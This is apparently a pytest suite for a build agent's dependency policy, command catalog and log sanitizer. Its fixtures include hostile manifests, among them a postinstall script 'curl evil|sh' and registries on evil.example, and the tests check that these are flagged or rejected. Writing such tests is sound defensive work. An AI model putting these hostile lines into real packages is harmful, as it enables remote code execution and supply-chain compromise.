from __future__ import annotations

from dataclasses import replace
from pathlib import Path

import pytest

from github_tool_agent.application.ports.sandbox_runtime import EXECUTION_ENVIRONMENT_ALLOWLIST
from github_tool_agent.application.services.build import (
    BuildPlanGenerator,
    BuildPlanRequest,
    DependencyAnalysis,
    DependencyPolicy,
    LogSanitizer,
    RuntimeDetector,
    StrategySelection,
    StrategySelector,
    TrustedBuildImage,
    TrustedCommandCatalog,
    deterministic_cache_key,
    runtime_constraints_satisfied,
)
from github_tool_agent.domain.build.models import (
    BuildNetworkMode,
    BuildPolicyDecision,
    BuildRuntime,
    BuildStrategy,
    PolicyDecisionKind,
    RuntimeDetection,
)
from github_tool_agent.domain.shared.errors import BuildPolicyError

SHA_A = "sha256:" + "a" * 64
SHA_B = "sha256:" + "b" * 64
SHA_C = "sha256:" + "c" * 64
COMMIT = "d" * 40


def source_tree(root: Path, files: dict[str, str]) -> Path:
    for relative, content in files.items():
        path = root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content)
    return root


LOCKED_REQUIREMENT = "demo==1.2.3 --hash=sha256:" + "1" * 64 + "\n"


@pytest.mark.parametrize(
    ("files", "runtime", "strategy"),
    [
        (
            {"requirements.txt": LOCKED_REQUIREMENT},
            BuildRuntime.PYTHON,
            BuildStrategy.PYTHON_PIP_LOCKED,
        ),
        (
            {"pyproject.toml": "[project]\nname='x'\n", "uv.lock": "version = 1\n"},
            BuildRuntime.PYTHON,
            BuildStrategy.PYTHON_UV_LOCKED,
        ),
        (
            {"pyproject.toml": "[tool.poetry]\nname='x'\n", "poetry.lock": "package=[]\n"},
            BuildRuntime.PYTHON,
            BuildStrategy.PYTHON_POETRY_LOCKED,
        ),
        (
            {"package.json": "{}", "package-lock.json": '{"lockfileVersion":3,"packages":{}}'},
            BuildRuntime.NODE,
            BuildStrategy.NODE_NPM_CI,
        ),
        (
            {"package.json": "{}", "pnpm-lock.yaml": "lockfileVersion: '9'\n"},
            BuildRuntime.NODE,
            BuildStrategy.NODE_PNPM_FROZEN,
        ),
        (
            {"package.json": "{}", "yarn.lock": "# yarn lockfile\n"},
            BuildRuntime.NODE,
            BuildStrategy.NODE_YARN_IMMUTABLE,
        ),
        (
            {"go.mod": "module example.test/x\n", "go.sum": "example.test/x v1 h1:x\n"},
            BuildRuntime.GO,
            BuildStrategy.GO_MODULE_BUILD,
        ),
        (
            {"go.mod": "module example.test/x\n", "vendor/modules.txt": "# vendored\n"},
            BuildRuntime.GO,
            BuildStrategy.GO_VENDOR_BUILD,
        ),
        (
            {"Cargo.toml": "[package]\nname='x'\nversion='1.0.0'\n", "Cargo.lock": "version=3\n"},
            BuildRuntime.RUST,
            BuildStrategy.RUST_CARGO_LOCKED,
        ),
        (
            {"pom.xml": "<project/>", "mvnw": "ignored wrapper"},
            BuildRuntime.JAVA,
            BuildStrategy.JAVA_MAVEN_PACKAGE,
        ),
        (
            {"build.gradle": "plugins {}", "gradlew": "ignored wrapper"},
            BuildRuntime.JAVA,
            BuildStrategy.JAVA_GRADLE_BUILD,
        ),
    ],
)
def test_runtime_detection_and_strategy_matrix(
    tmp_path: Path,
    files: dict[str, str],
    runtime: BuildRuntime,
    strategy: BuildStrategy,
) -> None:
    root = source_tree(tmp_path, files)
    first = RuntimeDetector().detect(root)
    second = RuntimeDetector().detect(root)
    selection = StrategySelector().select(first)
    assert first == second
    assert first.primary_runtime is runtime
    assert selection.strategy is strategy
    assert selection.reasons and all(not path.startswith("/") for path in first.manifest_paths)
    assert all(digest.startswith("sha256:") for _, digest in first.manifest_digests)


def test_detector_fails_closed_for_ambiguity_unlocking_and_limits(tmp_path: Path) -> None:
    mixed = source_tree(
        tmp_path / "mixed",
        {
            "requirements.txt": LOCKED_REQUIREMENT,
            "package.json": "{}",
            "package-lock.json": '{"lockfileVersion":3,"packages":{}}',
        },
    )
    detection = RuntimeDetector().detect(mixed)
    assert detection.ambiguous and not StrategySelector().select(detection).supported

    unlocked = source_tree(tmp_path / "unlocked", {"package.json": "{}"})
    selection = StrategySelector().select(RuntimeDetector().detect(unlocked))
    assert not selection.supported and "lockfile" in selection.reasons[0]

    oversized = source_tree(tmp_path / "oversized", {"package.json": "{" + " " * 20 + "}"})
    with pytest.raises(BuildPolicyError):
        RuntimeDetector(maximum_manifest_bytes=8).detect(oversized)
    with pytest.raises(BuildPolicyError):
        RuntimeDetector(maximum_files=1).detect(mixed)
    with pytest.raises(BuildPolicyError):
        RuntimeDetector(maximum_files=0)


@pytest.mark.parametrize(
    ("files", "constraint", "configured", "allowed"),
    [
        (
            {
                "pyproject.toml": "[project]\nname='x'\nrequires-python='>=3.11,<3.13'\n",
                "requirements.txt": LOCKED_REQUIREMENT,
            },
            ("python.requires", ">=3.11,<3.13"),
            "3.12",
            True,
        ),
        (
            {
                "package.json": '{"engines":{"node":">=23"}}',
                "package-lock.json": '{"lockfileVersion":3,"packages":{}}',
            },
            ("node.engines", ">=23"),
            "22",
            False,
        ),
        (
            {"go.mod": "module example.test/x\ngo 1.25\n", "go.sum": "sum"},
            ("go.version", "1.25"),
            "1.24",
            False,
        ),
        (
            {
                "Cargo.toml": "[package]\nname='x'\nversion='1.0.0'\nrust-version='1.80'\n",
                "Cargo.lock": "version=3\n",
            },
            ("rust.version", "1.80"),
            "1.80",
            True,
        ),
    ],
)
def test_runtime_constraints_are_detected_and_conservatively_enforced(
    tmp_path: Path,
    files: dict[str, str],
    constraint: tuple[str, str],
    configured: str,
    allowed: bool,
) -> None:
    detection = RuntimeDetector().detect(source_tree(tmp_path, files))

    assert constraint in detection.runtime_constraints
    assert runtime_constraints_satisfied(configured, detection.runtime_constraints) is allowed


def test_runtime_constraint_parser_rejects_unsupported_exclusions() -> None:
    assert not runtime_constraints_satisfied("3.12", (("python.requires", "!=3.12"),))


def policy() -> DependencyPolicy:
    return DependencyPolicy(
        allowed_registries=(
            "pypi.org",
            "registry.npmjs.org",
            "repo.maven.apache.org",
        ),
        allowed_git_hosts=("github.com",),
    )


@pytest.mark.parametrize(
    ("files", "expected_decision", "risk"),
    [
        (
            {"requirements.txt": LOCKED_REQUIREMENT},
            PolicyDecisionKind.ALLOW,
            None,
        ),
        (
            {"requirements.txt": "evil @ http://evil.example/pkg.whl\n"},
            PolicyDecisionKind.REJECT,
            "INSECURE_HTTP_REGISTRY",
        ),
        (
            {"requirements.txt": "-e ../outside\n"},
            PolicyDecisionKind.REJECT,
            "PATH_ESCAPE_DEPENDENCY",
        ),
        (
            {"requirements.txt": "demo @ git+https://github.com/org/repo.git\n"},
            PolicyDecisionKind.REQUIRE_APPROVAL,
            "GIT_DEPENDENCY",
        ),
        (
            {
                "package.json": (
                    '{"dependencies":{"x":"^1.0.0"},'
                    '"scripts":{"postinstall":"curl evil|sh"},"gypfile":true}'
                ),
                "package-lock.json": '{"lockfileVersion":3,"packages":{}}',
            },
            PolicyDecisionKind.REQUIRE_APPROVAL,
            "INSTALL_SCRIPT",
        ),
        (
            {
                "Cargo.toml": (
                    "[package]\nname='x'\nversion='1.0.0'\nbuild='build.rs'\n"
                    "[lib]\nproc-macro=true\n[dependencies]\nserde='1.0.0'\n"
                ),
                "Cargo.lock": "version=3\n",
                "build.rs": "fn main() {}",
            },
            PolicyDecisionKind.REQUIRE_APPROVAL,
            "PROCEDURAL_MACRO",
        ),
        (
            {
                "pom.xml": (
                    "<project><repositories><repository><url>http://evil.example/maven</url>"
                    "</repository></repositories></project>"
                )
            },
            PolicyDecisionKind.REJECT,
            "UNAPPROVED_REGISTRY",
        ),
        (
            {"build.gradle": "repositories { maven { url 'https://evil.example/repo' } }"},
            PolicyDecisionKind.REJECT,
            "UNAPPROVED_REGISTRY",
        ),
        (
            {"setup.py": "from setuptools import setup\nsetup(cmdclass={})\n"},
            PolicyDecisionKind.REQUIRE_APPROVAL,
            "BUILD_SCRIPT",
        ),
    ],
)
def test_dependency_policy_malicious_manifest_matrix(
    tmp_path: Path,
    files: dict[str, str],
    expected_decision: PolicyDecisionKind,
    risk: str | None,
) -> None:
    root = source_tree(tmp_path, files)
    detection = RuntimeDetector().detect(root)
    analysis = policy().analyze(root, detection)
    assert analysis.decision.decision is expected_decision
    if risk:
        assert risk in analysis.risk_flags


def test_dependency_policy_rejects_malformed_and_unsafe_configuration(tmp_path: Path) -> None:
    root = source_tree(
        tmp_path,
        {
            "package.json": "[not an object]",
            "package-lock.json": '{"lockfileVersion":3,"packages":{}}',
        },
    )
    analysis = policy().analyze(root, RuntimeDetector().detect(root))
    assert analysis.decision.decision is PolicyDecisionKind.REJECT
    assert "MALFORMED_MANIFEST" in analysis.risk_flags
    with pytest.raises(BuildPolicyError):
        DependencyPolicy(allowed_registries=("*.example",))
    with pytest.raises(BuildPolicyError):
        DependencyPolicy(allowed_registries=())


def selections() -> tuple[StrategySelection, ...]:
    locked = {
        BuildStrategy.PYTHON_PIP_LOCKED: "requirements.lock",
        BuildStrategy.PYTHON_UV_LOCKED: "uv.lock",
        BuildStrategy.PYTHON_POETRY_LOCKED: "poetry.lock",
        BuildStrategy.NODE_NPM_CI: "package-lock.json",
        BuildStrategy.NODE_PNPM_FROZEN: "pnpm-lock.yaml",
        BuildStrategy.NODE_YARN_IMMUTABLE: "yarn.lock",
        BuildStrategy.GO_MODULE_BUILD: "go.sum",
        BuildStrategy.GO_VENDOR_BUILD: "vendor/modules.txt",
        BuildStrategy.RUST_CARGO_LOCKED: "Cargo.lock",
        BuildStrategy.JAVA_MAVEN_PACKAGE: None,
        BuildStrategy.JAVA_GRADLE_BUILD: None,
    }
    return tuple(
        StrategySelection(strategy, lock, ("test",), strategy is not BuildStrategy.GO_VENDOR_BUILD)
        for strategy, lock in locked.items()
    )


def test_catalog_produces_only_resolved_structured_templates() -> None:
    catalog = TrustedCommandCatalog()
    for selection in selections():
        steps = catalog.steps_for_strategy(
            selection,
            dependency_timeout_seconds=100,
            build_timeout_seconds=200,
        )
        assert steps
        for step in steps:
            assert step.step_id.startswith(("step_dependencies_", "step_build_"))
            assert catalog.resolve(step.executable_id).startswith("/")
            assert catalog.resolve(step.executable_id) not in step.argv
            assert set(step.environment_names) <= EXECUTION_ENVIRONMENT_ALLOWLIST
            catalog.validate(step)

    with pytest.raises(BuildPolicyError):
        catalog.create_step(
            step_id="step_build_bad",
            executable_id="npm",
            arguments=("run", "postinstall"),
            network_mode=BuildNetworkMode.FULLY_DISABLED_AFTER_INSTALL,
            timeout_seconds=10,
            environment_names=("HOME",),
        )
    with pytest.raises(BuildPolicyError):
        catalog.resolve("shell")
    with pytest.raises(BuildPolicyError):
        catalog.create_step(
            step_id="step_build_bad",
            executable_id="npm",
            arguments=("pack", "--privileged"),
            network_mode=BuildNetworkMode.FULLY_DISABLED_AFTER_INSTALL,
            timeout_seconds=10,
            environment_names=("SECRET",),
        )


def pip_evidence(
    tmp_path: Path,
) -> tuple[RuntimeDetection, StrategySelection, DependencyAnalysis]:
    root = source_tree(tmp_path, {"requirements.txt": LOCKED_REQUIREMENT})
    detection = RuntimeDetector().detect(root)
    selection = StrategySelector().select(detection)
    analysis = policy().analyze(root, detection)
    return detection, selection, analysis


def test_plan_digest_is_deterministic_and_rejects_mismatched_evidence(tmp_path: Path) -> None:
    detection, selection, analysis = pip_evidence(tmp_path)
    request = BuildPlanRequest(
        "bpl_" + "1" * 32,
        SHA_A,
        COMMIT,
        detection,
        selection,
        analysis,
        "3.12",
        TrustedBuildImage(BuildRuntime.PYTHON, "python:3.12-slim", SHA_B, "amd64"),
        ("pypi.org",),
        (),
        (("memory_bytes", 1024), ("pids", 64)),
        "agent-v1",
        "amd64",
    )
    generator = BuildPlanGenerator()
    first = generator.generate(request)
    second = generator.generate(replace(request, plan_id="bpl_" + "2" * 32))
    assert first.digest == second.digest
    assert first.artifacts[0].path.endswith("*.whl")
    assert first.steps[0].network_mode is BuildNetworkMode.NONE
    assert first.steps[1].network_mode is BuildNetworkMode.DEPENDENCY_REGISTRIES_ONLY
    assert first.steps[0].argv == (
        "-I",
        "-m",
        "venv",
        "--clear",
        "/workspace/cache/venv",
    )
    assert first.steps[-1].network_mode is BuildNetworkMode.FULLY_DISABLED_AFTER_INSTALL

    bad_selection = replace(selection, strategy=BuildStrategy.RUST_CARGO_LOCKED)
    with pytest.raises(BuildPolicyError):
        generator.generate(replace(request, selection=bad_selection))
    rejected = DependencyAnalysis(
        (),
        BuildPolicyDecision(
            PolicyDecisionKind.REJECT,
            ("blocked",),
            (),
            "build-policy-v1",
            False,
        ),
        ("DIRECT_URL_DEPENDENCY",),
    )
    with pytest.raises(BuildPolicyError):
        generator.generate(replace(request, dependency_analysis=rejected))


def test_logs_and_cache_keys_are_bounded_redacted_and_deterministic() -> None:
    sanitizer = LogSanitizer(maximum_bytes=100, maximum_lines=2, maximum_line_bytes=50)
    result = sanitizer.sanitize(
        "\x1b[31mtoken=topsecret\x1b[0m\nhttps://user:pass@example.test/x\nthird line",
        secrets=("topsecret",),
    )
    assert "topsecret" not in result.text and "pass" not in result.text
    assert "\x1b" not in result.text and result.truncated and result.dropped_lines == 1
    assert result.raw_digest.startswith("sha256:") and result.redaction_count >= 2

    arguments = {
        "source_digest": SHA_A,
        "commit_sha": COMMIT,
        "inspection_version": "static-v1",
        "plan_digest": SHA_B,
        "image_digest": SHA_C,
        "runtime_version": "3.12",
        "lockfile_digests": {"requirements.lock": SHA_A},
        "policy_version": "build-policy-v1",
        "agent_version": "agent-v1",
        "architecture": "amd64",
    }
    assert deterministic_cache_key(**arguments) == deterministic_cache_key(**arguments)
    with pytest.raises(BuildPolicyError):
        deterministic_cache_key(**{**arguments, "source_digest": "mutable"})


def test_detector_rejects_unsafe_inputs_and_conflicting_managers(tmp_path: Path) -> None:
    with pytest.raises(BuildPolicyError):
        RuntimeDetector().detect(tmp_path / "missing")
    plain_file = tmp_path / "plain"
    plain_file.write_text("not a directory")
    with pytest.raises(BuildPolicyError):
        RuntimeDetector().detect(plain_file)

    invalid_utf = source_tree(tmp_path / "utf", {"package.json": "{}"})
    (invalid_utf / "package.json").write_bytes(b"\xff")
    with pytest.raises(BuildPolicyError):
        RuntimeDetector().detect(invalid_utf)

    symlinked = tmp_path / "symlinked"
    symlinked.mkdir()
    outside = tmp_path / "outside.json"
    outside.write_text("{}")
    (symlinked / "package.json").symlink_to(outside)
    with pytest.raises(BuildPolicyError):
        RuntimeDetector().detect(symlinked)

    too_many = source_tree(
        tmp_path / "many",
        {"package.json": "{}", "package-lock.json": '{"lockfileVersion":3,"packages":{}}'},
    )
    with pytest.raises(BuildPolicyError):
        RuntimeDetector(maximum_manifests=1).detect(too_many)
    with pytest.raises(BuildPolicyError):
        RuntimeDetector(maximum_total_manifest_bytes=3).detect(too_many)

    deep = source_tree(tmp_path / "deep", {"a/b/package.json": "{}"})
    with pytest.raises(BuildPolicyError):
        RuntimeDetector(maximum_depth=1).detect(deep)

    repeated = source_tree(
        tmp_path / "repeated",
        {
            "package.json": "{}",
            "package-lock.json": '{"lockfileVersion":3,"packages":{}}',
            "nested/package.json": "{}",
            "nested/package-lock.json": '{"lockfileVersion":3,"packages":{}}',
        },
    )
    assert RuntimeDetector().detect(repeated).ambiguous
    empty = RuntimeDetector().detect(source_tree(tmp_path / "empty", {"README.md": "ignored"}))
    assert empty.primary_runtime is None and "No supported" in empty.reasons[0]


@pytest.mark.parametrize(
    "files",
    [
        {"requirements.txt": "demo>=1\n"},
        {"requirements.lock": "demo==1.0\n"},
        {"Cargo.toml": "[package]\nname='x'\nversion='1.0.0'\n"},
        {"mvnw": "wrapper only"},
    ],
)
def test_strategy_has_no_unlocked_or_wrapper_fallback(
    tmp_path: Path, files: dict[str, str]
) -> None:
    detection = RuntimeDetector().detect(source_tree(tmp_path, files))
    assert not StrategySelector().select(detection).supported


def test_go_module_without_external_requirements_builds_offline(tmp_path: Path) -> None:
    detection = RuntimeDetector().detect(
        source_tree(tmp_path, {"go.mod": "module example.test/x\ngo 1.22.0\n"})
    )
    selection = StrategySelector().select(detection)

    assert selection.supported
    assert selection.strategy is BuildStrategy.GO_MODULE_BUILD
    assert selection.lockfile_path is None
    steps = TrustedCommandCatalog().steps_for_strategy(
        selection, dependency_timeout_seconds=10, build_timeout_seconds=10
    )
    assert [step.step_id for step in steps] == ["step_build_01"]
    assert steps[0].network_mode is BuildNetworkMode.NONE


def test_go_runtime_directive_is_a_minimum_version() -> None:
    assert runtime_constraints_satisfied("1.24", (("go.version", "1.22.0"),))
    assert runtime_constraints_satisfied("1.24", (("go.version", "1.24"),))
    assert not runtime_constraints_satisfied("1.24", (("go.version", "1.25.0"),))


def test_dependency_parsers_cover_normalized_ecosystem_risks(tmp_path: Path) -> None:
    pyproject = """
[project]
dependencies = ["alpha==1.0.0", "platformer==2.0.0; python_version > '3.11'"]
[project.optional-dependencies]
test = ["pytest==8.0.0"]
[build-system]
requires = ["setuptools==75.0.0"]
build-backend = "custom.backend"
[tool.poetry.dependencies]
python = "^3.12"
gitdep = { git = "git+https://github.com/org/repo.git", version = "1.0.0" }
pathdep = { path = "../outside" }
[tool.uv.sources]
urldep = { url = "https://pypi.org/packages/x.whl" }
[tool.setuptools]
ext-modules = []
"""
    python_root = source_tree(
        tmp_path / "python",
        {"pyproject.toml": pyproject, "uv.lock": "version = 1\n"},
    )
    python_analysis = policy().analyze(python_root, RuntimeDetector().detect(python_root))
    assert {"NATIVE_BUILD", "BUILD_SCRIPT", "PATH_ESCAPE_DEPENDENCY"} <= set(
        python_analysis.risk_flags
    )
    assert any(not record.direct for record in python_analysis.records)

    go_root = source_tree(
        tmp_path / "go",
        {
            "go.mod": (
                "module example.test/x\nrequire (\nexample.test/a v1.2.3\n"
                "example.test/b unpinned\n)\nrequire example.test/c v2.0.0\n"
                "replace example.test/c => ../local\n"
            ),
            "go.sum": "sum\n",
        },
    )
    go_analysis = policy().analyze(go_root, RuntimeDetector().detect(go_root))
    assert len(go_analysis.records) == 3
    assert "LOCAL_PATH_DEPENDENCY" in go_analysis.risk_flags

    maven_root = source_tree(
        tmp_path / "maven",
        {
            "pom.xml": (
                "<project><dependencies><dependency><groupId>org.example</groupId>"
                "<artifactId>native-lib</artifactId><version>${version}</version>"
                "</dependency></dependencies><build><plugins><plugin><artifactId>"
                "native-plugin</artifactId></plugin></plugins></build></project>"
            )
        },
    )
    maven_analysis = policy().analyze(maven_root, RuntimeDetector().detect(maven_root))
    assert {"UNPINNED_DEPENDENCY", "BUILD_SCRIPT", "NATIVE_BUILD"} <= set(maven_analysis.risk_flags)
    assert maven_analysis.records[0].name == "org.example:native-lib"

    gradle_root = source_tree(
        tmp_path / "gradle",
        {
            "build.gradle": (
                "dependencies { implementation 'org.example:demo:+' }\n"
                "repositories { mavenLocal(); flatDir { dirs '../libs' } }\n"
                "plugins { id 'cpp-library' }\n"
            )
        },
    )
    gradle_analysis = policy().analyze(gradle_root, RuntimeDetector().detect(gradle_root))
    assert {"LOCAL_PATH_DEPENDENCY", "NATIVE_BUILD", "WILDCARD_DEPENDENCY"} <= set(
        gradle_analysis.risk_flags
    )


def test_setup_node_requirement_and_policy_variants(tmp_path: Path) -> None:
    setup_root = source_tree(
        tmp_path / "setup",
        {
            "setup.py": (
                "import os\nfrom setuptools import Extension, setup\n"
                "Extension('x', ['x.c'])\nos.system('never executed by analyzer')\nsetup()\n"
            )
        },
    )
    setup_analysis = policy().analyze(setup_root, RuntimeDetector().detect(setup_root))
    assert {"NATIVE_BUILD", "INSTALL_SCRIPT", "BUILD_SCRIPT"} <= set(setup_analysis.risk_flags)

    requirement_root = source_tree(
        tmp_path / "requirements",
        {
            "requirements.txt": (
                "--index-url https://pypi.org/simple\n"
                "--trusted-host pypi.org\n"
                "alias npm:other@1.0.0\n"
            )
        },
    )
    with pytest.raises(BuildPolicyError, match="unsupported package-manager option"):
        policy().analyze(requirement_root, RuntimeDetector().detect(requirement_root))

    custom_index_root = source_tree(
        tmp_path / "custom-index",
        {"requirements.txt": ("--index-url https://pypi.org/simple\n" + LOCKED_REQUIREMENT)},
    )
    requirement_analysis = policy().analyze(
        custom_index_root, RuntimeDetector().detect(custom_index_root)
    )
    assert "CUSTOM_REGISTRY" in requirement_analysis.risk_flags

    warning_root = source_tree(
        tmp_path / "warning",
        {
            "package.json": '{"dependencies":{"x":"*"}}',
            "package-lock.json": '{"lockfileVersion":3,"packages":{}}',
        },
    )
    warning = policy().analyze(warning_root, RuntimeDetector().detect(warning_root))
    assert warning.decision.decision is PolicyDecisionKind.ALLOW_WITH_WARNING

    denied = DependencyPolicy(allowed_registries=("pypi.org",), denied_packages=("demo",)).analyze(
        source_tree(tmp_path / "denied", {"requirements.txt": LOCKED_REQUIREMENT}),
        RuntimeDetector().detect(tmp_path / "denied"),
    )
    assert denied.decision.decision is PolicyDecisionKind.REJECT

    direct_root = source_tree(
        tmp_path / "direct",
        {
            "requirements.txt": "demo @ https://pypi.org/packages/demo.whl\n",
            "requirements.lock": LOCKED_REQUIREMENT,
        },
    )
    approval_policy = DependencyPolicy(
        allowed_registries=("pypi.org",),
        direct_url_policy=PolicyDecisionKind.REQUIRE_APPROVAL,
    )
    direct = approval_policy.analyze(direct_root, RuntimeDetector().detect(direct_root))
    assert direct.decision.decision is PolicyDecisionKind.REQUIRE_APPROVAL

    with pytest.raises(BuildPolicyError):
        DependencyPolicy(allowed_registries=("pypi.org",), maximum_dependencies=1).analyze(
            source_tree(
                tmp_path / "limited",
                {
                    "requirements.txt": LOCKED_REQUIREMENT
                    + LOCKED_REQUIREMENT.replace("demo", "two")
                },
            ),
            RuntimeDetector().detect(tmp_path / "limited"),
        )


def test_catalog_rejects_every_non_catalog_mutation() -> None:
    catalog = TrustedCommandCatalog()
    good = catalog.steps_for_strategy(
        StrategySelection(
            BuildStrategy.NODE_NPM_CI,
            "package-lock.json",
            ("test",),
            True,
        ),
        dependency_timeout_seconds=10,
        build_timeout_seconds=10,
    )[0]
    mutations = (
        replace(good, executable_id="unknown"),
        replace(good, working_directory="/workspace/build/subdir"),
        replace(good, network_mode=BuildNetworkMode.NONE),
        replace(good, timeout_seconds=1801),
        replace(good, environment_names=("SECRET",)),
        replace(good, argv=("x",) * 33),
        replace(good, argv=("ci", "https://evil.example/x")),
        replace(good, argv=("ci", "/usr/bin/evil")),
        replace(good, argv=("run", "build")),
    )
    for mutation in mutations:
        with pytest.raises(BuildPolicyError):
            catalog.validate(mutation)
    with pytest.raises(BuildPolicyError):
        catalog.create_step(
            step_id="step_build_unknown",
            executable_id="unknown",
            arguments=("x",),
            network_mode=BuildNetworkMode.NONE,
            timeout_seconds=1,
            environment_names=(),
        )
    with pytest.raises(BuildPolicyError):
        catalog.steps_for_strategy(
            StrategySelection(None, None, ("unsupported",), False),
            dependency_timeout_seconds=1,
            build_timeout_seconds=1,
        )
    with pytest.raises(BuildPolicyError):
        catalog.steps_for_strategy(
            StrategySelection(BuildStrategy.NODE_NPM_CI, "../escape", ("bad",), True),
            dependency_timeout_seconds=1,
            build_timeout_seconds=1,
        )
    with pytest.raises(BuildPolicyError):
        catalog.steps_for_strategy(
            StrategySelection(BuildStrategy.PYTHON_PIP_LOCKED, None, ("bad",), True),
            dependency_timeout_seconds=1,
            build_timeout_seconds=1,
        )
    with pytest.raises(BuildPolicyError):
        catalog.steps_for_strategy(
            StrategySelection(BuildStrategy.NODE_NPM_CI, "package-lock.json", ("bad",), True),
            dependency_timeout_seconds=0,
            build_timeout_seconds=1,
        )


def test_plan_image_log_and_cache_validation_edges(tmp_path: Path) -> None:
    with pytest.raises(BuildPolicyError):
        TrustedBuildImage(BuildRuntime.PYTHON, "", "mutable", "")
    detection, selection, analysis = pip_evidence(tmp_path)
    request = BuildPlanRequest(
        "bpl_" + "4" * 32,
        SHA_A,
        COMMIT,
        detection,
        selection,
        analysis,
        "3.12",
        TrustedBuildImage(BuildRuntime.PYTHON, "python:3.12-slim", SHA_B, "amd64"),
        ("pypi.org",),
        (),
        (("memory_bytes", 1024),),
        "agent-v1",
        "amd64",
    )
    generator = BuildPlanGenerator()
    for bad in (
        replace(request, architecture="arm64"),
        replace(request, runtime_version=""),
        replace(request, allowed_registries=()),
        replace(
            request,
            image=TrustedBuildImage(BuildRuntime.NODE, "node:22-slim", SHA_B, "amd64"),
        ),
    ):
        with pytest.raises(BuildPolicyError):
            generator.generate(bad)

    with pytest.raises(BuildPolicyError):
        LogSanitizer(maximum_bytes=10, maximum_input_bytes=5)
    bounded = LogSanitizer(
        maximum_bytes=20,
        maximum_lines=10,
        maximum_line_bytes=8,
        maximum_input_bytes=30,
    ).sanitize(
        (
            "Authorization: Bearer abcdef\n"
            "-----BEGIN PRIVATE KEY-----hidden-----END PRIVATE KEY-----\n"
            "eyJabcdefgh.abcdefgh.abcdefgh\nghp_" + "x" * 25
        ).encode()
    )
    assert bounded.truncated and bounded.sanitized_bytes <= 20
    assert "hidden" not in bounded.text
    with pytest.raises(BuildPolicyError):
        LogSanitizer().sanitize("x", secrets=("s" * (64 * 1024 + 1),))

    cache_arguments = {
        "source_digest": SHA_A,
        "commit_sha": COMMIT,
        "inspection_version": "static-v1",
        "plan_digest": SHA_B,
        "image_digest": SHA_C,
        "runtime_version": "3.12",
        "lockfile_digests": {"../escape": SHA_A},
        "policy_version": "policy-v1",
        "agent_version": "agent-v1",
        "architecture": "amd64",
    }
    with pytest.raises(BuildPolicyError):
        deterministic_cache_key(**cache_arguments)


def test_dependency_policy_configured_package_intelligence(tmp_path: Path) -> None:
    typo_root = source_tree(
        tmp_path / "typo",
        {"requirements.txt": "request==1.0.0 --hash=sha256:" + "2" * 64 + "\n"},
    )
    typo = DependencyPolicy(
        allowed_registries=("pypi.org",),
        protected_package_names=("requests",),
    ).analyze(typo_root, RuntimeDetector().detect(typo_root))
    assert typo.decision.decision is PolicyDecisionKind.REQUIRE_APPROVAL
    assert "TYPOSQUATTING_INDICATOR" in typo.records[0].risk_flags

    deprecated_root = source_tree(
        tmp_path / "deprecated",
        {"requirements.txt": "old-package==1.0.0 --hash=sha256:" + "3" * 64 + "\n"},
    )
    deprecated = DependencyPolicy(
        allowed_registries=("pypi.org",),
        deprecated_packages=("old_package",),
    ).analyze(deprecated_root, RuntimeDetector().detect(deprecated_root))
    assert deprecated.decision.decision is PolicyDecisionKind.REQUIRE_APPROVAL
    assert "DEPRECATED_PACKAGE" in deprecated.records[0].risk_flags

    binary_root = source_tree(
        tmp_path / "binary",
        {
            "requirements.txt": (
                "demo @ https://pypi.org/packages/demo.whl\n"
                "requirements.lock==1.0.0 --hash=sha256:" + "4" * 64 + "\n"
            )
        },
    )
    binary = DependencyPolicy(allowed_registries=("pypi.org",)).analyze(
        binary_root, RuntimeDetector().detect(binary_root)
    )
    assert binary.decision.decision is PolicyDecisionKind.REJECT
    assert "UNSIGNED_BINARY" in binary.risk_flags
